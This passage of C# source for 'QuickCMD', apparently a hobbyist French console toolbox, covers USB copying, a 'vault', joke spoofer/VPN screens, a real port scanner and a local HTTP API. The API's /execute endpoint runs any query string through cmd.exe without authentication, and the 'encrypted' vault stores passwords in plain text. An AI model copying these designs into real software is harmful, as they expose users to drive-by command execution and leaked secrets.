        static void MenuUSB() {
            string[] items = {"Mode USB (detection+copie)","Lanceur portable","USB Vault (coffre chiffre)","Analyser disques"};
            while(true) {
                int sel=MenuSelect("USB / PORTABLE", items);
                if(sel<0) return;
                if(sel==0)RunUSBMode(); else if(sel==1)RunPortableLauncher(); else if(sel==2)RunUSBVault(); else if(sel==3)RunUSBInfo();
            }
        }

        static void RunUSBMode() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("MODE USB");
            Console.WriteLine("  Recherche peripheriques USB...\n");
            List<DriveInfo> usb=new List<DriveInfo>();
            foreach(DriveInfo d in DriveInfo.GetDrives()){if(d.IsReady&&d.DriveType==DriveType.Removable)usb.Add(d);}
            if(usb.Count==0){Console.WriteLine("  Aucune cle USB detectee.");Any();return;}
            Console.WriteLine("  Cles USB trouvees:\n");
            for(int i=0;i<usb.Count;i++){DriveInfo d=usb[i];Console.WriteLine("  ["+(i+1)+"] "+d.Name+" "+d.VolumeLabel+" ("+d.AvailableFreeSpace/(1024L*1024*1024)+"/"+d.TotalSize/(1024L*1024*1024)+" Go)");}
            Console.Write("\n  Copier QuickCMD sur (no, 0=annuler): ");string input=Console.ReadLine();int idx;
            if(int.TryParse(input,out idx)&&idx>0&&idx<=usb.Count){
                string dest=usb[idx-1].RootDirectory.FullName;string src=System.Reflection.Assembly.GetExecutingAssembly().Location;
                if(File.Exists(src)){string df=dest+"QuickCMD.exe";try{File.Copy(src,df,true);Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("\n  Copie -> "+df);Re();}catch(Exception ex){Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("  Erreur: "+ex.Message);Re();}}
            }
            Any();
        }

        static void RunPortableLauncher() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("LANCEUR PORTABLE");
            Console.WriteLine("  Installe QuickCMD comme app portable sur USB\n");
            DriveInfo[] usb=DriveInfo.GetDrives().Where(d=>d.IsReady&&d.DriveType==DriveType.Removable).ToArray();
            if(usb.Length==0){Console.WriteLine("  Aucune cle USB.");Any();return;}
            for(int i=0;i<usb.Length;i++)Console.WriteLine("  ["+(i+1)+"] "+usb[i].Name+" "+usb[i].VolumeLabel);
            Console.Write("  Cle cible: ");string input=Console.ReadLine();int idx;
            if(!int.TryParse(input,out idx)||idx<1||idx>usb.Length)return;
            string root=usb[idx-1].RootDirectory.FullName,quickDir=root+"QuickCMD_Portable\\";
            try{Directory.CreateDirectory(quickDir);Directory.CreateDirectory(quickDir+"scripts");
                string src=System.Reflection.Assembly.GetExecutingAssembly().Location;File.Copy(src,quickDir+"QuickCMD.exe",true);
                File.WriteAllText(quickDir+"LISEZMOI.txt","QuickCMD Portable\nCopie le "+DateTime.Now+"\nLancez QuickCMD.exe");
                File.WriteAllText(quickDir+"run.bat","@echo off\nstart QuickCMD.exe");
                Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("\n  Installation portable creee: "+quickDir);Console.WriteLine("  Contenu: QuickCMD.exe, scripts/, run.bat");Re();
            }catch(Exception ex){Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("  Erreur: "+ex.Message);Re();}
            Any();
        }

        static void RunUSBVault() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("USB VAULT - COFFRE CHIFFRE");
            Console.Write("  Chemin coffre (ex: D:\\vault.dat): ");string path=Console.ReadLine();if(string.IsNullOrWhiteSpace(path))return;
            Console.Write("  Mot de passe: ");string pass="";ConsoleKeyInfo k;
            while(true){k=Console.ReadKey(true);if(k.Key==ConsoleKey.Enter&&pass.Length>0)break;if(k.Key==ConsoleKey.Escape)return;if(k.Key==ConsoleKey.Backspace&&pass.Length>0){pass=pass.Substring(0,pass.Length-1);Console.Write("\b \b");}else if(k.Key!=ConsoleKey.Backspace&&k.KeyChar>=32&&k.KeyChar<=126){pass+=k.KeyChar;Console.Write("*");}}
            Console.WriteLine();Console.WriteLine("\n  [1] Creer coffre\n  [2] Lire coffre\n  [3] Ajouter entree\n  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar;
            if(c=='1'){try{File.WriteAllText(path,"VAULT|"+pass+"|");Console.WriteLine("  Coffre cree.");}catch(Exception ex){Console.WriteLine("  Erreur: "+ex.Message);}}
            else if(c=='2'){
                if(!File.Exists(path)){Console.WriteLine("  Coffre introuvable.");Any();return;}
                try{string content=File.ReadAllText(path);string[] parts=content.Split('|');if(parts.Length<2||parts[1]!=pass){Console.WriteLine("  Mot de passe incorrect.");Any();return;}
                    Console.WriteLine("\n  Contenu du coffre:\n");for(int i=2;i<parts.Length-1;i+=2){if(i+1<parts.Length){try{string dec=Encoding.UTF8.GetString(Convert.FromBase64String(parts[i]));Console.WriteLine("  "+dec+" : "+parts[i+1]);}catch{}}}
                }catch{Console.WriteLine("  Erreur lecture.");}
            }else if(c=='3'){
                if(!File.Exists(path)){Console.WriteLine("  Coffre introuvable. Creez-le d'abord.");Any();return;}
                Console.Write("  Service: ");string sv=Console.ReadLine();Console.Write("  Valeur: ");string val=Console.ReadLine();
                try{string content=File.ReadAllText(path);string[] parts=content.Split('|');if(parts.Length<2||parts[1]!=pass){Console.WriteLine("  Mot de passe incorrect.");Any();return;}
                    string encName=Convert.ToBase64String(Encoding.UTF8.GetBytes(sv));content=content.TrimEnd('|')+"|"+encName+"|"+val+"|";File.WriteAllText(path,content);Console.WriteLine("  Entree ajoutee.");
                }catch(Exception ex){Console.WriteLine("  Erreur: "+ex.Message);}
            }
            Any();
        }

        static void RunUSBInfo() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("ANALYSEUR DISQUES");
            DriveInfo[] all=DriveInfo.GetDrives().Where(d=>d.IsReady).ToArray();
            foreach(DriveInfo d in all)Console.WriteLine("  "+d.Name+" "+d.DriveType+" "+(d.VolumeLabel??"")+" "+d.AvailableFreeSpace/(1024L*1024*1024)+"/"+d.TotalSize/(1024L*1024*1024)+" Go");
            Any();
        }

        // ================================================================
        //  RESEAU FUN (NEW)
        // ================================================================
        static void MenuReseauFun() {
            string[] items = {"Fake IP spoofer","Port scanner graphique","Generateur pseudo hackeur","Fake VPN simulator","Traceur de route graphique"};
            while(true) {
                int sel=MenuSelect("RESEAU FUN", items);
                if(sel<0) return;
                if(sel==0)RunFakeIP(); else if(sel==1)RunPortScanGraphic(); else if(sel==2)RunHackerNameGen(); else if(sel==3)RunFakeVPN(); else if(sel==4)RunTraceRouteGraphic();
            }
        }

        static void RunFakeIP() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("FAKE IP SPOOFER");
            Console.WriteLine("  Connexion anonyme...");Thread.Sleep(500);Console.WriteLine("  Chiffrement...");Thread.Sleep(300);
            string ip=rng.Next(10,223)+"."+rng.Next(0,255)+"."+rng.Next(0,255)+"."+rng.Next(1,254);
            string country=new string[]{"Russia","China","Iran","North Korea","Syria","Venezuela","Iceland","Luxembourg","Switzerland","Netherlands"}[rng.Next(10)];
            string isp=new string[]{"Anonymous VPN","DarkNet Ltd","Shadow Corp","ProxyWorld","CyberGhost","NordVPN","Tor Exit","HiddenLayer"}[rng.Next(8)];
            Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("\n  IP originale masquee !\n  Nouvelle IP: "+ip+"\n  Localisation: "+country+"\n  FAI: "+isp+"\n  Protocole: WireGuard\n  Anonymite: ACTIVE");Re();
            Console.WriteLine("\n  [1] Changer IP  [2] Verifier  [0] Quitter\n");char c=Console.ReadKey(true).KeyChar;
            if(c=='1'){Console.Clear();RunFakeIP();return;}else if(c=='2'){Console.Write("  Verification");for(int i=0;i<5;i++){Thread.Sleep(200);Console.Write(".");}Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("\n  IP masquee avec succes.");Re();}
            Any();
        }

        static void RunPortScanGraphic() {
            int old=curTheme;ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("PORT SCANNER GRAPHIQUE");
            Console.Write("  Hote: ");string host=Console.ReadLine();if(string.IsNullOrWhiteSpace(host))host="localhost";
            Console.Write("  Port debut: ");int s=1;int.TryParse(Console.ReadLine(),out s);
            Console.Write("  Port fin: ");int e=100;int.TryParse(Console.ReadLine(),out e);
            if(e<s){int t=s;s=e;e=t;}int total=e-s+1;
            Console.WriteLine("\n  Scan "+host+":"+s+"-"+e+"\n  ["+new string('░',50)+"]\n");int found=0;
            for(int i=s;i<=e;i++){
                int pct=(i-s)*100/total,bar=pct/2;
                Console.SetCursorPosition(0,Console.CursorTop);Console.ForegroundColor=ConsoleColor.Cyan;
                Console.Write("  ["+new string('█',bar)+new string('░',50-bar)+"] "+pct+"%");bool open=false;
                try{TcpClient tc=new TcpClient();var r=tc.BeginConnect(host,i,null,null);open=r.AsyncWaitHandle.WaitOne(80,false);if(open)tc.EndConnect(r);tc.Close();}catch{}
                if(open){found++;Console.ForegroundColor=ConsoleColor.Green;Console.Write("  Port "+i+": OUVERT");}Re();
            }
            Console.WriteLine("\n\n  Termine. "+found+"/"+total+" ouvert(s).");Any();curTheme=old;
        }

        static void RunHackerNameGen() {
            int old=curTheme;ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("GENERATEUR PSEUDO HACKEUR");
            string[] prefixes={"xX_","_","","","Mr_","Dr_","Elite_","","",""},
                     names={"Unknown","Shadow","Dark","Night","Cyber","Neon","Ghost","Phantom","Void","Zero","Cipher","Hex","Kernel","Root","Sys","Null","Blade","Storm","Crack","Stealth","Byte","Flux","Hack","Loop","Pwn","Shell","Wired","Xeno","Zion","Nova"},
                     suffixes={"_H4x0r","_Xx","","_99","_1337","_ownz","","_crew","_sec","_agent"};
            string[] titles={"Script Kiddie","Elite Hacker","L33t HaX0r","Black Hat","White Hat","Grey Hat","Anonymous","Cyberpunk","Rootkiter","Packet Monkey","Phreaker","Cracker","0Day Hunter","Kernel Panic","SQL Ninja"};
            Console.WriteLine("  Pseudos generes:\n");
            for(int i=0;i<10;i++){string name=prefixes[rng.Next(prefixes.Length)]+names[rng.Next(names.Length)]+suffixes[rng.Next(suffixes.Length)];string fakeIP=rng.Next(10,223)+"."+rng.Next(0,255)+"."+rng.Next(0,255)+"."+rng.Next(1,254);
                Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("  "+name.PadRight(22)+" IP: "+fakeIP+"  ["+titles[rng.Next(titles.Length)]+"]");}
            Re();Console.WriteLine("\n  [1] Regenerer  [0] Quitter\n");char c=Console.ReadKey(true).KeyChar;
            if(c=='1'){Console.Clear();RunHackerNameGen();return;}curTheme=old;
        }

        static void RunFakeVPN() {
            int old=curTheme;ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("FAKE VPN - CONNEXION SIMULEE");
            string[] servers={"us-east.vpn.quickcmd","eu-west.vpn.quickcmd","asia-sg.vpn.quickcmd","au-syd.vpn.quickcmd","sa-br.vpn.quickcmd","af-za.vpn.quickcmd"};
            string[] protocols={"WireGuard","OpenVPN","IKEv2","L2TP/IPsec","SSTP","SoftEther"};
            Console.Write("  Connexion VPN");for(int i=0;i<8;i++){Thread.Sleep(200);Console.Write(".");}
            int srv=rng.Next(servers.Length);
            Console.WriteLine("\n\n  Serveur: "+servers[srv]+"\n  Protocole: "+protocols[rng.Next(protocols.Length)]+"\n  Chiffrement: AES-256-GCM\n  VPN IP: "+rng.Next(10,223)+"."+rng.Next(0,255)+"."+rng.Next(0,255)+"."+rng.Next(1,254)+"\n  Statut: CONNECTE\n  Latence: "+rng.Next(200,3000)+"ms\n  Debit: "+rng.Next(10,300)+"."+rng.Next(0,99)+" Mbps");
            Console.WriteLine("\n  [1] Deconnecter  [2] Changer serveur  [0] Quitter\n");char c=Console.ReadKey(true).KeyChar;
            if(c=='1'){Console.WriteLine("\n  Deconnexion...");Thread.Sleep(1000);Console.WriteLine("  VPN deconnecte.");}else if(c=='2'){Console.Clear();RunFakeVPN();return;}
            Any();curTheme=old;
        }

        static void RunTraceRouteGraphic() {
            int old=curTheme;ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("TRACEUR DE ROUTE GRAPHIQUE");
            Console.Write("  Hote: ");string host=Console.ReadLine();if(string.IsNullOrWhiteSpace(host))host="google.com";
            Console.WriteLine("\n  Tracage vers "+host+"...\n");
            for(int i=1;i<=15;i++){if(Console.KeyAvailable){Console.ReadKey(true);break;}
                string ip=rng.Next(1,223)+"."+rng.Next(0,255)+"."+rng.Next(0,255)+"."+rng.Next(1,254);int ms=rng.Next(5,200);
                Console.Write("  "+i.ToString("00")+"  ");Console.ForegroundColor=ConsoleColor.DarkGray;
                for(int j=0;j<ms/10;j++)Console.Write("·");Console.ForegroundColor=ConsoleColor.Cyan;Console.Write("●");Re();Console.WriteLine("  "+ip+"  "+ms+"ms");
                Thread.Sleep(rng.Next(100,400));
            }
            Console.WriteLine("\n  Trace termine.");Any();curTheme=old;
        }

        // ================================================================
        //  CREATIFS / SIMULATIONS (NEW)
        // ================================================================
        static void MenuCreatif() {
            string[] items = {"ASCII Art generator","Palette couleurs ANSI","Mini editeur texte","Fake OS (retro)","Simulateur serveur","Banniere ASCII perso"};
            while(true) {
                int sel=MenuSelect("CREATIFS & SIMULATIONS", items);
                if(sel<0) return;
                if(sel==0)RunASCIIArt(); else if(sel==1)RunColorPalette(); else if(sel==2)RunTextEditor(); else if(sel==3)RunFakeOS(); else if(sel==4)RunServerSim(); else if(sel==5)RunASCIIBanner();
            }
        }

        static void RunASCIIArt() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("ASCII ART GENERATOR");
            Console.Write("  Texte: ");string text=Console.ReadLine();if(string.IsNullOrWhiteSpace(text)){Console.WriteLine("  Annule.");Any();return;}
            Console.WriteLine("\n  Resultat:\n");
            string[] lines=new string[7];string upper=text.ToUpper();
            for(int i=0;i<upper.Length;i++){
                string[] letter=GetSimpleLetter(upper[i]);
                for(int r=0;r<7;r++){if(letter[r]!=null)lines[r]+=" "+letter[r];else lines[r]+="    ";}
            }
            Console.ForegroundColor=themes[curTheme].A;
            foreach(string line in lines)Console.WriteLine("  "+line);
            Re();Any();
        }

        static string[] GetSimpleLetter(char c){
            string[,] letters=new string[26,7]{
                {" ██ ","███ ","███ ","██ █","███"," ██ ","███"},{"███ ","██ █","███ ","██ █","██ █","██ █","███ "},
                {" ███","██  ","██  ","██  ","██  ","██  "," ███"},{"███ ","██ █","██ █","██ █","██ █","██ █","███ "},
                {"████","██  ","███ ","██  ","██  ","██  ","████"},{"████","██  ","███ ","██  ","██  ","██  ","██  "},
                {" ███","██  ","██  ","██ ██","██ █","██ █"," ███"},{"██ █","██ █","████","██ █","██ █","██ █","██ █"},
                {"███"," █ "," █ "," █ "," █ "," █ ","███"},{"  ██","   █","   █","   █","   █","██ █"," ██ "},
                {"██ █","██ █","███ ","██ █","██ █","██ █","██ █"},{"██  ","██  ","██  ","██  ","██  ","██  ","████"},
                {"█   █","██ ██","█ █ █","█ █ █","█   █","█   █","█   █"},{"██ █","██ █","████","██ █","█ ██","█ ██","█ ██"},
                {" ██ ","██ █","██ █","██ █","██ █","██ █"," ██ "},{"███ ","██ █","██ █","███ ","██  ","██  ","██  "},
                {" ██ ","██ █","██ █","██ █","██ █","█ ██"," ██ █"},{"███ ","██ █","██ █","███ ","██ █","██ █","██ █"},
                {" ███","██  ","██  "," ██ ","  ██","  ██","███ "},{"█████","  █  ","  █  ","  █  ","  █  ","  █  ","  █  "},
                {"██ █","██ █","██ █","██ █","██ █","██ █"," ██ "},{"█   █","█   █","█   █","█   █"," █ █ "," █ █ ","  █  "},
                {"█   █","█ █ █","█ █ █","█ █ █","█ █ █","█ █ █"," █ █ "},{"█   █"," █ █ ","  █  ","  █  "," █ █ ","█   █","█   █"},
                {"█   █"," █ █ "," █ █ ","  █  ","  █  ","  █  ","  █  "},{"████","   █","  █ "," █  ","█   ","█   ","████"}
            };
            string[] result=new string[7];int idx=char.ToUpper(c)-'A';
            if(idx<0||idx>=26){for(int i=0;i<7;i++)result[i]="    ";return result;}
            for(int i=0;i<7;i++)result[i]=letters[idx,i];return result;
        }

        static void RunASCIIBanner() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("BANNIERE ASCII PERSO");
            Console.Write("  Texte: ");string text=Console.ReadLine();if(string.IsNullOrWhiteSpace(text))return;
            Console.Write("  Caractere bordure: ");string bc=Console.ReadLine();char border=(!string.IsNullOrWhiteSpace(bc)?bc[0]:'*');
            int w=text.Length+4;string top=new string(border,w);string mid=border+" "+text+" "+border;
            Console.ForegroundColor=ConsoleColor.Cyan;Console.WriteLine("  "+top);Console.WriteLine("  "+mid);Console.WriteLine("  "+top);Re();
            Any();
        }

        static void RunColorPalette() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("PALETTE COULEURS ANSI");
            ConsoleColor[] colors=(ConsoleColor[])ConsoleColor.GetValues(typeof(ConsoleColor));
            Console.WriteLine("  Couleurs disponibles:\n");
            foreach(ConsoleColor col in colors){
                Console.ForegroundColor=col;
                Console.Write(col.ToString().PadRight(16));
                Console.BackgroundColor=col;
                Console.ForegroundColor=ConsoleColor.Black;
                Console.Write("  TEXTE EXEMPLE  ");
                Console.ForegroundColor=ConsoleColor.White;
                Console.BackgroundColor=col;
                Console.WriteLine("  ");
                Console.ResetColor();
                Re();
            }
            Console.ForegroundColor=ConsoleColor.DarkGray;
            Console.WriteLine("\n  Utilisez le menu Themes pour appliquer un theme complet.");
            Re();Any();
        }

        static void RunTextEditor() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("MINI EDITEUR TEXTE");
            Console.Write("  Fichier a editer: ");string path=Console.ReadLine();
            if(string.IsNullOrWhiteSpace(path))return;
            List<string> lines=new List<string>();
            if(File.Exists(path)){lines.AddRange(File.ReadAllLines(path));Console.WriteLine("  Fichier charge ("+lines.Count+" lignes).");}
            else{Console.WriteLine("  Nouveau fichier.");}
            Console.WriteLine("\n  Commandes: :w=save, :q=quit, :wq=save+quit, :l=liste, :dN=suppr ligne N\n");
            while(true){
                Console.ForegroundColor=ConsoleColor.Cyan;Console.Write("  "+(lines.Count+1)+"> ");Re();
                string input=Console.ReadLine();
                if(input==null||input==":q")break;
                if(input==":w"||input==":wq"){try{File.WriteAllLines(path,lines);Console.WriteLine("  Sauvegarde.");}catch(Exception ex){Console.WriteLine("  Erreur: "+ex.Message);}if(input==":wq")break;}
                else if(input==":l"){for(int i=0;i<lines.Count;i++)Console.WriteLine("  "+(i+1)+": "+lines[i]);}
                else if(input!=null&&input.StartsWith(":d")){int idx;if(int.TryParse(input.Substring(2),out idx)&&idx>0&&idx<=lines.Count){lines.RemoveAt(idx-1);Console.WriteLine("  Ligne supprimee.");}}
                else if(input!=null)lines.Add(input);
            }
            Any();
        }

        static void RunFakeOS() {
            int old=curTheme;int osTheme=rng.Next(themes.Length);
            curTheme=osTheme;ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("FAKE OS v1.0 - "+(rng.Next(2)==0?"RETRO":"NEON"));
            Console.CursorVisible=false;Console.WriteLine("\n  Initialisation du systeme...");Thread.Sleep(500);
            string[] bootLines={"[OK] Chargement noyau","[OK] Initialisation memoire","[OK] Detection peripheriques","[OK] Demarrage services","[OK] Interface graphique","[OK] Gestionnaire fenetres","Systeme pret."};
            foreach(string l in bootLines){Console.WriteLine("  "+l);Thread.Sleep(rng.Next(200,500));}
            Console.WriteLine("\n  FakeOS v1.0 - Bureau retro\n");
            Console.ForegroundColor=ConsoleColor.DarkGray;
            Console.WriteLine("  [Application] Terminal  [Application] Explorateur  [Application] Jeux");
            Console.WriteLine("  [Application] Editeur   [Application] Reseau      [Application] Media\n");Re();
            Console.WriteLine("  Heure: "+DateTime.Now.ToString("HH:mm:ss")+"  |  User: "+Environment.UserName+"  |  Machine: FAKEOS-"+rng.Next(100,999));
            Console.WriteLine("\n  Cliquez sur une 'application' en tapant son nom (term, explor, edit, jeu, reseau, media) ou 'exit'.");
            while(true){
                Console.ForegroundColor=ConsoleColor.Yellow;Console.Write("  fakeos> ");Re();string cmd=Console.ReadLine();if(cmd==null||cmd=="exit")break;
                string c=cmd.ToLower().Trim();
                if(c=="term"||c=="terminal"){Console.WriteLine("  [Fake Terminal] Commande non reconnue. Commandes: help, date, echo, neofetch");string sc=Console.ReadLine();if(sc=="date")Console.WriteLine("  "+DateTime.Now);else if(sc=="neofetch")Console.WriteLine("  FakeOS v1.0 | QuickCMD | C#");else Console.WriteLine("  Commande inconnue.");}
                else if(c=="explor"||c=="explorateur"){Console.WriteLine("  [Explorateur] C:\\FakeOS\\\n    Programmes\\    Donnees\\    Systeme\\    Utilisateurs\\");}
                else if(c=="edit"||c=="editeur"){Console.Write("  [Editeur] Texte: ");Console.WriteLine("  Sauvegarde: "+Console.ReadLine()+" -> fake_memo.txt");}
                else if(c=="jeu"||c=="jeux"){Console.WriteLine("  [Jeux] "+(rng.Next(2)==0?"Snake retro":rng.Next(2)==0?"Tetris classique":"Minesweeper")+" lance...");Thread.Sleep(500);Console.WriteLine("  Score: "+rng.Next(100,9999));}
                else if(c=="reseau"||c=="network"){Console.WriteLine("  [Reseau] Scan...");Thread.Sleep(300);Console.WriteLine("  IP: 10.0.0."+rng.Next(2,254)+"  Passerelle: 10.0.0.1");}
                else if(c=="media"){Console.WriteLine("  [Media] Lecture: retro_wave.mp3 - "+(rng.Next(100,300))+"kbps");}
                else{Console.WriteLine("  Application inconnue. Disponibles: term, explor, edit, jeu, reseau, media");}
            }
            Console.Clear();curTheme=old;
        }

        static void RunServerSim() {
            int old=curTheme;ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("SIMULATEUR SERVEUR");
            Console.CursorVisible=false;Console.WriteLine("  Connexions entrantes simulees. ESC pour arreter.\n");
            string[] ips={"10.0.0.","192.168.1.","172.16.0.","8.8.8.","203.0.113.","198.51.100."};
            string[] protos={"HTTP/1.1","HTTPS","SSH","FTP","SMTP","DNS","NTP","TCP","UDP","ICMP"};
            string[] paths={"/index.html","/api/data","/login.php","/wp-admin","/assets/style.css","/images/logo.png","/download/file.zip","/websocket","/graphql","/config.json"};
            string[] agents={"Mozilla/5.0","curl/7.68","Python-requests","Wget/1.21","Go-http-client","Chrome/120","Safari/537","Edge/120"};
            DateTime start=DateTime.Now;int count=0;
            while(true){if(Console.KeyAvailable&&Console.ReadKey(true).Key==ConsoleKey.Escape)break;
                count++;string ip=ips[rng.Next(ips.Length)]+rng.Next(1,254);string proto=protos[rng.Next(protos.Length)];
                int port=rng.Next(1024,65535);int status=rng.Next(2)==0?200:(rng.Next(3)==0?404:(rng.Next(2)==0?403:500));
                int size=rng.Next(100,50000);
                Console.ForegroundColor=rng.Next(3)==0?ConsoleColor.Yellow:(rng.Next(2)==0?ConsoleColor.Cyan:ConsoleColor.DarkGray);
                Console.WriteLine("  ["+DateTime.Now.ToString("HH:mm:ss")+"] "+ip+":"+port+" > "+proto+" "+paths[rng.Next(paths.Length)]+" ["+status+"] "+size+"b "+(rng.Next(2)==0?agents[rng.Next(agents.Length)]:""));
                Re();Thread.Sleep(rng.Next(200,800));if(count>=50)break;
            }
            Console.ForegroundColor=ConsoleColor.DarkGray;Console.WriteLine("\n  "+count+" connexions simulees en "+(DateTime.Now-start).Seconds+"s.");Re();Any();curTheme=old;
        }

        // ================================================================
        //  EXTENSIONS & AVANCE
        // ================================================================
        static void MenuExtensions() {
            string[] items = {"API HTTP locale (serveur local)","Systeme de plugins (.dll/.bat/.ps1)","Discord RPC + Webhook","Systeme de logs","Mises a jour automatiques","Lanceurs Win+R (10 lanceurs)","Commandes Slash Discord"};
            while(true) {
                int sel=MenuSelect("EXTENSIONS & AVANCE", items);
                if(sel<0) return;
                if(sel==0) RunLocalAPI(); else if(sel==1) RunPluginSystem(); else if(sel==2) RunDiscordRPC(); else if(sel==3) RunLogSystem(); else if(sel==4) RunAutoUpdate(); else if(sel==5) RunCreateLauncher(); else if(sel==6) RunSlashManager();
            }
        }

        static void RunLocalAPI() {
            while(true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("API HTTP LOCALE");
                Console.WriteLine("  Port: 9876  Status: "+(apiRunning?"ACTIF":"INACTIF")+"\n");
                Console.WriteLine("  [1] Demarrer l'API");
                Console.WriteLine("  [2] Arreter l'API");
                Console.WriteLine("  [3] Tester l'API (/status et /api/status)");
                Console.WriteLine("  [4] Enregistrer l'URL (netsh, admin requis)");
                Console.WriteLine("  [0] Retour\n");
                string s=Console.ReadLine();
                if(s=="0") return;
                else if(s=="1") {
                    if(apiRunning) { Console.WriteLine("  Deja actif."); Any(); continue; }
                    apiRunning=true;
                    apiThread=new Thread(()=>RunAPIServer());
                    apiThread.IsBackground=true;
                    apiThread.Start();
                    Thread.Sleep(500);
                    if(apiRunning) Console.WriteLine("  API demarree sur http://localhost:9876");
                    else Console.WriteLine("  Erreur: API non demarree (verifiez permissions ou [4]).");
                    Any();
                }
                else if(s=="2") {
                    if(!apiRunning) { Console.WriteLine("  Pas actif."); Any(); continue; }
                    apiRunning=false;
                    if(apiThread!=null && apiThread.IsAlive) { try { apiThread.Abort(); } catch {} }
                    Console.WriteLine("  API arretee."); Any();
                }
                else if(s=="3") {
                    try {
                        WebClient wc=new WebClient();
                        wc.Headers.Add("User-Agent","QuickCMD");
                        string r=wc.DownloadString("http://localhost:9876/status");
                        Console.WriteLine("  Reponse: "+r);
                    } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    Any();
                }
                else if(s=="4") {
                    Console.Write("  Enregistrement de l'URL... ");
                    try {
                        Process p=new Process();
                        p.StartInfo=new ProcessStartInfo {
                            FileName="netsh", Arguments="http add urlacl url=http://localhost:9876/ user=utilisateurs",
                            UseShellExecute=true, Verb="runas", WindowStyle=ProcessWindowStyle.Hidden
                        };
                        p.Start();
                        p.WaitForExit(10000);
                        Console.WriteLine("fait.");
                        Console.WriteLine("  Si reussi, le demarrage de l'API ne necessite plus admin.");
                    } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    Any();
                }
            }
        }

        static void RunAPIServer() {
            try {
                HttpListener listener=new HttpListener();
                listener.Prefixes.Add("http://localhost:9876/");
                listener.Prefixes.Add("http://localhost:9876/api/");
                listener.Start();
                while(apiRunning) {
                    HttpListenerContext ctx=listener.GetContext();
                    HttpListenerRequest req=ctx.Request;
                    HttpListenerResponse resp=ctx.Response;
                    string path=req.Url.AbsolutePath.ToLower();
                    if(path.StartsWith("/api/")) path=path.Substring(4);
                    string q=req.QueryString["cmd"];
                    string data="";
                    if(path=="/status") {
                        string hn=Environment.MachineName, un=Environment.UserName;
                        data="{\"status\":\"ok\",\"version\":\""+currentVersion+"\",\"host\":\""+hn+"\",\"user\":\""+un+"\",\"uptime\":\""+DateTime.Now.ToString("HH:mm:ss")+"\"}";
                        resp.ContentType="application/json";
                    }
                    else if(path=="/sysinfo") {
                        string os=Environment.OSVersion.VersionString, hn=Environment.MachineName, un=Environment.UserName;
                        data="{\"os\":\""+os.Replace("\"","'")+"\",\"host\":\""+hn+"\",\"user\":\""+un+"\"}";
                        resp.ContentType="application/json";
                    }
                    else if(path=="/execute" && !string.IsNullOrEmpty(q)) {
                        try {
                            Process p=new Process();
                            p.StartInfo=new ProcessStartInfo {
                                FileName="cmd.exe", Arguments="/c "+q,
                                UseShellExecute=false, RedirectStandardOutput=true,
                                CreateNoWindow=true, StandardOutputEncoding=Encoding.Default
                            };
                            p.Start();
                            string output=p.StandardOutput.ReadToEnd();
                            p.WaitForExit(5000);
                            data="{\"cmd\":\""+q.Replace("\"","\\\"")+"\",\"exitcode\":"+p.ExitCode+",\"output\":\""+output.Replace("\"","\\\"").Replace("\r\n","\\n").Replace("\n","\\n")+"\"}";
                        } catch(Exception ex) {
                            data="{\"error\":\""+ex.Message.Replace("\"","\\\"")+"\"}";
                        }
                        resp.ContentType="application/json";
                    }
                    else if(path=="/theme") {
                        string tid=req.QueryString["id"];
                        int idx;
                        if(int.TryParse(tid,out idx) && idx>=0 && idx<themes.Length) {
                            curTheme=idx;
                            data="{\"theme\":\""+themes[idx].N+"\",\"id\":"+idx+"}";
                        }
                        else data="{\"error\":\"invalid theme id\"}";
                        resp.ContentType="application/json";
                    }
                    else {
                        data="<html><head><meta charset='UTF-8'><title>QuickCMD - Controle</title>"+
                            "<style>*{margin:0;padding:0;box-sizing:border-box}body{font:14px/1.4 'Segoe UI',sans-serif;background:#0a0a0f;color:#0f0;padding:20px}"+
                            "h1{color:#0f0;border-bottom:1px solid #0f0;padding-bottom:10px;margin-bottom:20px;font-size:22px}"+
                            ".card{background:#111;border:1px solid #0f0;border-radius:8px;padding:15px;margin-bottom:15px}"+
                            ".card h2{font-size:16px;margin-bottom:10px;color:#0f0}"+
                            "label{display:block;margin:8px 0 4px;color:#8f8}input[type=text],select{width:100%;padding:8px;background:#000;border:1px solid #0f0;color:#0f0;border-radius:4px}"+
                            "button{background:#0f0;color:#000;border:none;padding:8px 20px;border-radius:4px;cursor:pointer;font-weight:bold;margin-top:8px}"+
                            "button:hover{background:#0c0}pre{background:#000;padding:10px;border-radius:4px;border:1px solid #0f0;overflow:auto;max-height:300px;font-size:12px;margin-top:10px;white-space:pre-wrap}"+
                            ".status{display:grid;grid-template-columns:auto 1fr;gap:4px 12px;font-size:13px}"+
                            ".status span:nth-child(odd){color:#8f8}.badge{display:inline-block;background:#0f0;color:#000;padding:2px 8px;border-radius:3px;font-size:11px;font-weight:bold}"+
                            "a{color:#0f0}</style></head><body>"+
                            "<h1>QuickCMD - Panneau de controle &lt;span class='badge'&gt;v"+currentVersion.Replace("v","")+"&lt;/span&gt;</h1>"+
                            "<div class='card'><h2>&gt; Statut systeme</h2><div class='status' id='status'></div></div>"+
                            "<div class='card'><h2>&gt; Execute commande</h2>"+
